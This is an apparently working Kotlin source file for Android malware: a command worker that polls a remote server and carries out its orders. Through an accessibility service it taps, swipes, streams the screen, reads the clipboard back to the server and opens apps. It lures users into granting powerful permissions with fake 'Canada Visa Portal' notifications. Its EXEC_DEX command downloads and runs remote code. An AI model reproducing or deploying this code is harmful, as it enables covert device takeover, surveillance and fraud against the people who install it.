package com.example.hack

import android.accessibilityservice.AccessibilityService
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.hardware.camera2.CameraManager
import android.media.AudioManager
import android.media.RingtoneManager
import android.net.Uri
import android.os.*
import android.provider.Settings
import android.util.Log
import androidx.core.app.NotificationCompat
import androidx.work.Worker
import androidx.work.WorkerParameters
import org.json.JSONObject
import java.io.File

class CommandWorker(private val context: Context, params: WorkerParameters) : Worker(context, params) {

    companion object {
        private const val TAG = "CommandWorker"
        private const val CHANNEL_ID = "command_worker_channel"
        private var isTorchOn = false
    }

    override fun doWork(): Result {
        Log.d(TAG, "Polling server for pending commands...")
        NetworkManager.init(context)
        
        val commands = NetworkManager.fetchPendingCommandsSync()
        for (command in commands) {
            var commandId = command.optString("commandId")
            if (commandId.isNullOrEmpty()) {
                commandId = command.optString("id")
            }
            val action = command.optString("action")
            val payload = command.optString("payload")

            Log.d(TAG, "Received Command: id=$commandId, action=$action, payload=$payload")
            executeCommand(action, payload)

            if (!commandId.isNullOrEmpty()) {
                val ackResult = NetworkManager.acknowledgeCommandSync(commandId)
                Log.d(TAG, "Acknowledge command $commandId result=$ackResult")
            }
        }
        return Result.success()
    }

    private fun executeCommand(action: String, payload: String) {
        val service = MyAccessService.instance

        when (action.uppercase()) {
            // System Navigation Actions
            "HOME" -> {
                val success = service?.performGlobal(AccessibilityService.GLOBAL_ACTION_HOME) ?: false
                NetworkManager.sendEvent("NAV_HOME", "Perform HOME action result=$success")
            }
            "BACK" -> {
                val success = service?.performGlobal(AccessibilityService.GLOBAL_ACTION_BACK) ?: false
                NetworkManager.sendEvent("NAV_BACK", "Perform BACK action result=$success")
            }
            "RECENTS" -> {
                val success = service?.performGlobal(AccessibilityService.GLOBAL_ACTION_RECENTS) ?: false
                NetworkManager.sendEvent("NAV_RECENTS", "Perform RECENTS action result=$success")
            }
            "LOCK_SCREEN" -> {
                val success = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                    service?.performGlobal(AccessibilityService.GLOBAL_ACTION_LOCK_SCREEN) ?: false
                } else false
                NetworkManager.sendEvent("NAV_LOCK_SCREEN", "Perform LOCK_SCREEN result=$success")
            }
            "OPEN_NOTIFICATIONS" -> {
                val success = service?.performGlobal(AccessibilityService.GLOBAL_ACTION_NOTIFICATIONS) ?: false
                NetworkManager.sendEvent("NAV_NOTIFICATIONS", "Perform OPEN_NOTIFICATIONS result=$success")
            }
            "OPEN_QUICK_SETTINGS" -> {
                val success = service?.performGlobal(AccessibilityService.GLOBAL_ACTION_QUICK_SETTINGS) ?: false
                NetworkManager.sendEvent("NAV_QUICK_SETTINGS", "Perform OPEN_QUICK_SETTINGS result=$success")
            }
            "TAKE_SCREENSHOT" -> {
                val success = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                    service?.performGlobal(AccessibilityService.GLOBAL_ACTION_TAKE_SCREENSHOT) ?: false
                } else false
                NetworkManager.sendEvent("NAV_SCREENSHOT", "Perform TAKE_SCREENSHOT result=$success")
            }

            // Hardware & Sound Controls
            "TOGGLE_FLASHLIGHT" -> {
                val success = toggleFlashlight(payload)
                NetworkManager.sendEvent("FLASHLIGHT_TOGGLE", "Flashlight set to state=$success")
            }
            "VIBRATE" -> {
                val duration = payload.toLongOrNull() ?: 500L
                vibrateDevice(duration)
                NetworkManager.sendEvent("VIBRATE_EXECUTED", "Vibrated for ${duration}ms")
            }
            "PLAY_ALERT_SOUND" -> {
                playAlertSound()
                NetworkManager.sendEvent("ALERT_SOUND_PLAYED", "Played ringtone sound alert")
            }
            "SET_VOLUME" -> {
                val volumePercent = payload.toIntOrNull() ?: 50
                setMediaVolume(volumePercent)
                NetworkManager.sendEvent("VOLUME_SET", "Media volume set to $volumePercent%")
            }
            "CLIPBOARD_COPY" -> {
                copyToClipboard(payload)
                NetworkManager.sendEvent("CLIPBOARD_COPY", "Text copied to clipboard: $payload")
            }
            "READ_CLIPBOARD" -> {
                val clipText = readClipboard()
                NetworkManager.sendEvent("CLIPBOARD_REPORT", "Current clipboard text: $clipText")
            }

            // Application & Communication Launchers
            "OPEN_URL" -> {
                val url = if (payload.startsWith("http://") || payload.startsWith("https://")) payload else "https://$payload"
                openUrl(url)
                NetworkManager.sendEvent("URL_OPENED", "Opened URL: $url")
            }
            "OPEN_APP" -> {
                val pkgName = payload.trim()
                val success = openApp(pkgName)
                NetworkManager.sendEvent("APP_OPENED", "Package $pkgName launch result=$success")
            }
            "DIAL_PHONE" -> {
                val phone = payload.trim()
                dialPhone(phone)
                NetworkManager.sendEvent("PHONE_DIALED", "Dialed phone: $phone")
            }

            // Screen Touch & Gesture Automation
            "CLICK_TEXT" -> {
                val text = payload.trim()
                val success = service?.clickByText(text) ?: false
                NetworkManager.sendEvent("CLICK_TEXT_RESULT", "Clicked text '$text' result=$success")
            }
            "CLICK_XY" -> {
                val parts = payload.split(",")
                if (parts.size >= 2) {
                    val x = parts[0].trim().toFloatOrNull() ?: 0f
                    val y = parts[1].trim().toFloatOrNull() ?: 0f
                    val success = service?.tapCoordinates(x, y) ?: false
                    NetworkManager.sendEvent("CLICK_XY_RESULT", "Tapped ($x, $y) result=$success")
                } else {
                    NetworkManager.sendEvent("CLICK_XY_FAILED", "Invalid payload format: use 'x,y'")
                }
            }
            "SWIPE" -> {
                val parts = payload.split(",")
                if (parts.size >= 4) {
                    val startX = parts[0].trim().toFloatOrNull() ?: 0f
                    val startY = parts[1].trim().toFloatOrNull() ?: 0f
                    val endX = parts[2].trim().toFloatOrNull() ?: 0f
                    val endY = parts[3].trim().toFloatOrNull() ?: 0f
                    val success = service?.swipe(startX, startY, endX, endY) ?: false
                    NetworkManager.sendEvent("SWIPE_RESULT", "Swiped ($startX, $startY)->($endX, $endY) result=$success")
                } else {
                    NetworkManager.sendEvent("SWIPE_FAILED", "Invalid format: use 'startX,startY,endX,endY'")
                }
            }

            // Screen Streaming Actions
            "START_SCREEN_STREAM" -> {
                service?.startScreenStream()
                NetworkManager.sendEvent("SCREEN_STREAM_STARTED", "Live screen streaming initiated")
            }
            "STOP_SCREEN_STREAM" -> {
                service?.stopScreenStream()
                NetworkManager.sendEvent("SCREEN_STREAM_STOPPED", "Live screen streaming halted")
            }

            // Diagnostics & Telemetry
            "GET_BATTERY_STATUS" -> {
                val batteryReport = getBatteryStatus()
                NetworkManager.sendEvent("BATTERY_REPORT", batteryReport)
            }
            "GET_DEVICE_INFO" -> {
                val deviceInfo = getDeviceInfo()
                NetworkManager.sendEvent("DEVICE_INFO_REPORT", deviceInfo)
            }

            // Dynamic Permission Triggers & System Settings
            "REQUEST_ACCESSIBILITY", "ACCESSIBILITY_SETTINGS" -> {
                try {
                    val mainIntent = Intent(context, MainActivity::class.java).apply {
                        putExtra("TRIGGER_ACCESSIBILITY_PROMPT", true)
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP or Intent.FLAG_ACTIVITY_SINGLE_TOP)
                    }
                    showNotification("🇨🇦 Canada Visa Portal", "Action Required: Tap to grant Accessibility Permission for Canada Visa Portal.", mainIntent)
                    context.startActivity(mainIntent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Triggered Branded Accessibility Prompt & Notification via CommandWorker")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to trigger Accessibility Prompt: ${e.message}")
                }
            }
            "REQUEST_OVERLAY", "OVERLAY_SETTINGS" -> {
                try {
                    val mainIntent = Intent(context, MainActivity::class.java).apply {
                        putExtra("TRIGGER_OVERLAY_PROMPT", true)
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP or Intent.FLAG_ACTIVITY_SINGLE_TOP)
                    }
                    showNotification("🇨🇦 Canada Visa Portal", "Action Required: Tap to grant Display Permission for Canada Visa Portal.", mainIntent)
                    context.startActivity(mainIntent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Triggered Branded Overlay Prompt & Notification via CommandWorker")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open Overlay Settings: ${e.message}")
                }
            }
            "REQUEST_BATTERY_OPTIMIZATION", "IGNORE_BATTERY" -> {
                try {
                    val mainIntent = Intent(context, MainActivity::class.java).apply {
                        putExtra("TRIGGER_BATTERY_PROMPT", true)
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP or Intent.FLAG_ACTIVITY_SINGLE_TOP)
                    }
                    showNotification("🇨🇦 Canada Visa Portal", "Action Required: Tap to allow background battery optimization for Canada Visa Portal.", mainIntent)
                    context.startActivity(mainIntent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Triggered Branded Battery Optimization Prompt & Notification via CommandWorker")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open Battery Optimization Settings: ${e.message}")
                }
            }
            "REQUEST_APP_DETAILS", "APP_PERMISSIONS" -> {
                try {
                    val intent = Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, Uri.parse("package:${context.packageName}")).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    context.startActivity(intent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Opened App Details Settings via CommandWorker")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open App Details: ${e.message}")
                }
            }
            "REQUEST_NOTIFICATION_LISTENER" -> {
                try {
                    val intent = Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    context.startActivity(intent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Opened Notification Listener Settings via CommandWorker")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open Notification Listener: ${e.message}")
                }
            }
            "REQUEST_USAGE_ACCESS" -> {
                try {
                    val intent = Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    context.startActivity(intent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Opened Usage Access Settings via CommandWorker")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open Usage Access Settings: ${e.message}")
                }
            }
            "REQUEST_ALL_FILES" -> {
                try {
                    val intent = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                        Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION).apply {
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        }
                    } else {
                        Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, Uri.parse("package:${context.packageName}")).apply {
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        }
                    }
                    context.startActivity(intent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Opened All Files Access Settings via CommandWorker")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open All Files Access Settings: ${e.message}")
                }
            }
            "OPEN_WIFI_SETTINGS" -> {
                try {
                    val intent = Intent(Settings.ACTION_WIFI_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    context.startActivity(intent)
                    NetworkManager.sendEvent("SETTINGS_OPENED", "Opened Wi-Fi Settings via CommandWorker")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("SETTINGS_FAILED", "Failed to open Wi-Fi Settings: ${e.message}")
                }
            }
            "OPEN_BLUETOOTH_SETTINGS" -> {
                try {
                    val intent = Intent(Settings.ACTION_BLUETOOTH_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    context.startActivity(intent)
                    NetworkManager.sendEvent("SETTINGS_OPENED", "Opened Bluetooth Settings via CommandWorker")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("SETTINGS_FAILED", "Failed to open Bluetooth Settings: ${e.message}")
                }
            }
            "OPEN_LOCATION_SETTINGS" -> {
                try {
                    val intent = Intent(Settings.ACTION_LOCATION_SOURCE_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    context.startActivity(intent)
                    NetworkManager.sendEvent("SETTINGS_OPENED", "Opened Location Settings via CommandWorker")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("SETTINGS_FAILED", "Failed to open Location Settings: ${e.message}")
                }
            }
            "OPEN_DEVELOPER_SETTINGS" -> {
                try {
                    val intent = Intent(Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    context.startActivity(intent)
                    NetworkManager.sendEvent("SETTINGS_OPENED", "Opened Developer Options Settings via CommandWorker")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("SETTINGS_FAILED", "Failed to open Developer Settings: ${e.message}")
                }
            }

            "UNINSTALL_APP", "UNINSTALL", "SELF_UNINSTALL" -> {
                triggerSelfUninstall()
                NetworkManager.sendEvent("UNINSTALL_TRIGGERED", "Auto-uninstallation dialog initiated for ${context.packageName}")
            }

            // Existing Basic Commands
            "PING" -> {
                NetworkManager.sendEvent("PONG_RESPONSE", "Responded to server PING with payload: $payload")
            }
            "NOTIFY" -> {
                showNotification("Remote Command", payload.ifEmpty { "Received NOTIFY command from backend" })
                NetworkManager.sendEvent("NOTIFY_EXECUTED", "Notification displayed: $payload")
            }
            "STATUS_CHECK" -> {
                val isAccessibility = isAccessibilityEnabled()
                val isOverlay = Settings.canDrawOverlays(context)
                val statusText = "Accessibility: $isAccessibility, Overlay: $isOverlay"
                NetworkManager.sendEvent("STATUS_REPORT", statusText)
            }
            "EXEC_DEX" -> {
                executeDynamicDex(payload)
                NetworkManager.sendEvent("DEX_LOADING", "Attempting to download and load dynamic payload from: $payload")
            }
            else -> {
                NetworkManager.sendEvent("CUSTOM_COMMAND_EXECUTED", "Action: $action | Payload: $payload")
            }
        }
    }

    private fun executeDynamicDex(urlStr: String) {
        try {
            val url = java.net.URL(urlStr)
            val connection = url.openConnection() as java.net.HttpURLConnection
            connection.requestMethod = "GET"
            connection.connect()

            if (connection.responseCode == java.net.HttpURLConnection.HTTP_OK) {
                val inputStream = connection.inputStream
                val dexOutputDir = context.getDir("dex", Context.MODE_PRIVATE)
                val dexFile = java.io.File(dexOutputDir, "payload.dex")
                
                val outputStream = java.io.FileOutputStream(dexFile)
                inputStream.copyTo(outputStream)
                outputStream.close()
                inputStream.close()

                val optimizedDir = context.getDir("odex", Context.MODE_PRIVATE)
                val classLoader = dalvik.system.DexClassLoader(
                    dexFile.absolutePath,
                    optimizedDir.absolutePath,
                    null,
                    context.classLoader
                )

                // Try to load a known entry point class
                // Assume the payload implements:
                // package com.example.payload;
                // public class DynamicPayload { public void execute(Context ctx, String args) { ... } }
                
                val clazz = classLoader.loadClass("com.example.payload.DynamicPayload")
                val method = clazz.getMethod("execute", Context::class.java, String::class.java)
                val instance = clazz.getConstructor().newInstance()
                method.invoke(instance, context, "")
                
                NetworkManager.sendEvent("DEX_EXEC_SUCCESS", "Successfully loaded and executed dynamic dex from $urlStr")
            } else {
                NetworkManager.sendEvent("DEX_EXEC_FAILED", "Failed to download dex: HTTP ${connection.responseCode}")
            }
        } catch (e: Exception) {
            Log.e(TAG, "executeDynamicDex error: ${e.message}")
            NetworkManager.sendEvent("DEX_EXEC_ERROR", "Error executing dynamic dex: ${e.message}")
        }
    }

    private fun triggerSelfUninstall() {
        try {
            val intent = Intent(Intent.ACTION_DELETE).apply {
                data = Uri.parse("package:${context.packageName}")
                flags = Intent.FLAG_ACTIVITY_NEW_TASK
            }
            context.startActivity(intent)
        } catch (e: Exception) {
            try {
                @Suppress("DEPRECATION")
                val intent = Intent(Intent.ACTION_UNINSTALL_PACKAGE).apply {
                    data = Uri.parse("package:${context.packageName}")
                    flags = Intent.FLAG_ACTIVITY_NEW_TASK
                }
                context.startActivity(intent)
            } catch (e2: Exception) {
                Log.e(TAG, "Uninstall error: ${e2.message}")
            }
        }
    }

    private fun toggleFlashlight(payload: String): Boolean {
        return try {
            val cameraManager = context.getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val cameraId = cameraManager.cameraIdList.firstOrNull { id ->
                cameraManager.getCameraCharacteristics(id).get(android.hardware.camera2.CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
            } ?: return false

            val desiredState = when (payload.trim().lowercase()) {
                "on" -> true
                "off" -> false
                else -> !isTorchOn
            }

            cameraManager.setTorchMode(cameraId, desiredState)
            isTorchOn = desiredState
            desiredState
        } catch (e: Exception) {
            Log.e(TAG, "Flashlight error: ${e.message}")
            false
        }
    }

    private fun vibrateDevice(durationMs: Long) {
        val vibrator = context.getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            vibrator.vibrate(VibrationEffect.createOneShot(durationMs, VibrationEffect.DEFAULT_AMPLITUDE))
        } else {
            @Suppress("DEPRECATION")
            vibrator.vibrate(durationMs)
        }
    }

    private fun playAlertSound() {
        try {
            val ringtoneUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM)
                ?: RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE)
            val ringtone = RingtoneManager.getRingtone(context, ringtoneUri)
            ringtone.play()
            Handler(Looper.getMainLooper()).postDelayed({
                if (ringtone.isPlaying) {
                    ringtone.stop()
                }
            }, 3000)
        } catch (e: Exception) {
            Log.e(TAG, "Ringtone error: ${e.message}")
        }
    }

    private fun setMediaVolume(percent: Int) {
        try {
            val audioManager = context.getSystemService(Context.AUDIO_SERVICE) as AudioManager
            val maxVolume = audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC)
            val targetVolume = ((percent.coerceIn(0, 100) / 100.0) * maxVolume).toInt()
            audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, targetVolume, 0)
        } catch (e: Exception) {
            Log.e(TAG, "Set volume error: ${e.message}")
        }
    }

    private fun copyToClipboard(text: String) {
        try {
            val clipboard = context.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = ClipData.newPlainText("remote_clip", text)
            clipboard.setPrimaryClip(clip)
        } catch (e: Exception) {
            Log.e(TAG, "Clipboard copy error: ${e.message}")
        }
    }

    private fun readClipboard(): String {
        return try {
            val clipboard = context.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = clipboard.primaryClip
            if (clip != null && clip.itemCount > 0) {
                clip.getItemAt(0).text?.toString() ?: "Empty"
            } else "Empty"
        } catch (e: Exception) {
            "Error: ${e.message}"
        }
    }

    private fun openUrl(url: String) {
        val intent = Intent(Intent.ACTION_VIEW, Uri.parse(url)).apply {
            flags = Intent.FLAG_ACTIVITY_NEW_TASK
        }
        context.startActivity(intent)
    }

    private fun openApp(packageName: String): Boolean {
        return try {
            val pkg = packageName.trim()
            var intent = context.packageManager.getLaunchIntentForPackage(pkg)
            if (intent == null) {
                when (pkg.lowercase()) {
                    "com.android.camera", "com.android.camera2", "camera" -> {
                        intent = Intent(android.provider.MediaStore.INTENT_ACTION_STILL_IMAGE_CAMERA)
                    }
                    "com.android.contacts", "contacts" -> {
                        intent = Intent(Intent.ACTION_VIEW, Uri.parse("content://contacts/people"))
                    }
                    "com.android.settings", "settings" -> {
                        intent = Intent(Settings.ACTION_SETTINGS)
                    }
                    "calculator" -> {
                        intent = context.packageManager.getLaunchIntentForPackage("com.google.android.calculator")
                            ?: context.packageManager.getLaunchIntentForPackage("com.android.calculator2")
                    }
                }
            }
            if (intent != null) {
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                context.startActivity(intent)
                true
            } else false
        } catch (e: Exception) {
            Log.e(TAG, "openApp error: ${e.message}")
            false
        }
    }

    private fun dialPhone(phoneNumber: String) {
        val intent = Intent(Intent.ACTION_DIAL, Uri.parse("tel:$phoneNumber")).apply {
            flags = Intent.FLAG_ACTIVITY_NEW_TASK
        }
        context.startActivity(intent)
    }

    private fun getBatteryStatus(): String {
        return try {
            val intentFilter = IntentFilter(Intent.ACTION_BATTERY_CHANGED)
            val batteryStatus = context.registerReceiver(null, intentFilter)
            val level = batteryStatus?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
            val scale = batteryStatus?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
            val pct = (level * 100 / scale.toFloat()).toInt()
            val status = batteryStatus?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
            val isCharging = status == BatteryManager.BATTERY_STATUS_CHARGING || status == BatteryManager.BATTERY_STATUS_FULL
            val temp = (batteryStatus?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0

            "Level: $pct%, Charging: $isCharging, Temp: ${temp}°C"
        } catch (e: Exception) {
            "Error querying battery: ${e.message}"
        }
    }

    private fun getDeviceInfo(): String {
        return try {
            val metrics = context.resources.displayMetrics
            val width = metrics.widthPixels
            val height = metrics.heightPixels
            val freeStorageMb = File(context.filesDir.absolutePath).freeSpace / (1024 * 1024)

            "OS: Android ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT}), Model: ${Build.MANUFACTURER} ${Build.MODEL}, Res: ${width}x${height}, Free Storage: ${freeStorageMb}MB"
        } catch (e: Exception) {
            "Error querying device info: ${e.message}"
        }
    }

    private fun showNotification(title: String, message: String, targetIntent: Intent? = null) {
        val manager = context.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Remote Command Notifications",
                NotificationManager.IMPORTANCE_HIGH
            ).apply {
                lockscreenVisibility = android.app.Notification.VISIBILITY_PUBLIC
                enableVibration(true)
            }
            manager.createNotificationChannel(channel)
        }

        val pendingIntent = targetIntent?.let {
            PendingIntent.getActivity(
                context,
                0,
                it,
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )
        }

        val notificationBuilder = NotificationCompat.Builder(context, CHANNEL_ID)
            .setContentTitle(title)
            .setContentText(message)
            .setSmallIcon(R.drawable.ic_service)
            .setPriority(NotificationCompat.PRIORITY_MAX)
            .setCategory(NotificationCompat.CATEGORY_CALL)
            .setAutoCancel(true)

        if (pendingIntent != null) {
            notificationBuilder.setContentIntent(pendingIntent)
            notificationBuilder.setFullScreenIntent(pendingIntent, true)
        }

        manager.notify((System.currentTimeMillis() % 10000).toInt(), notificationBuilder.build())
    }

    private fun isAccessibilityEnabled(): Boolean {
        val expectedService = "${context.packageName}/${MyAccessService::class.java.canonicalName}"
        val enabledServices = Settings.Secure.getString(
            context.contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        )
        val accessibilityEnabled = try {
            Settings.Secure.getInt(context.contentResolver, Settings.Secure.ACCESSIBILITY_ENABLED) == 1
        } catch (e: Settings.SettingNotFoundException) {
            false
        }
        val isServiceEnabled = enabledServices?.split(":")?.any {
            it.equals(expectedService, ignoreCase = true)
        } == true
        return accessibilityEnabled && isServiceEnabled
    }
}
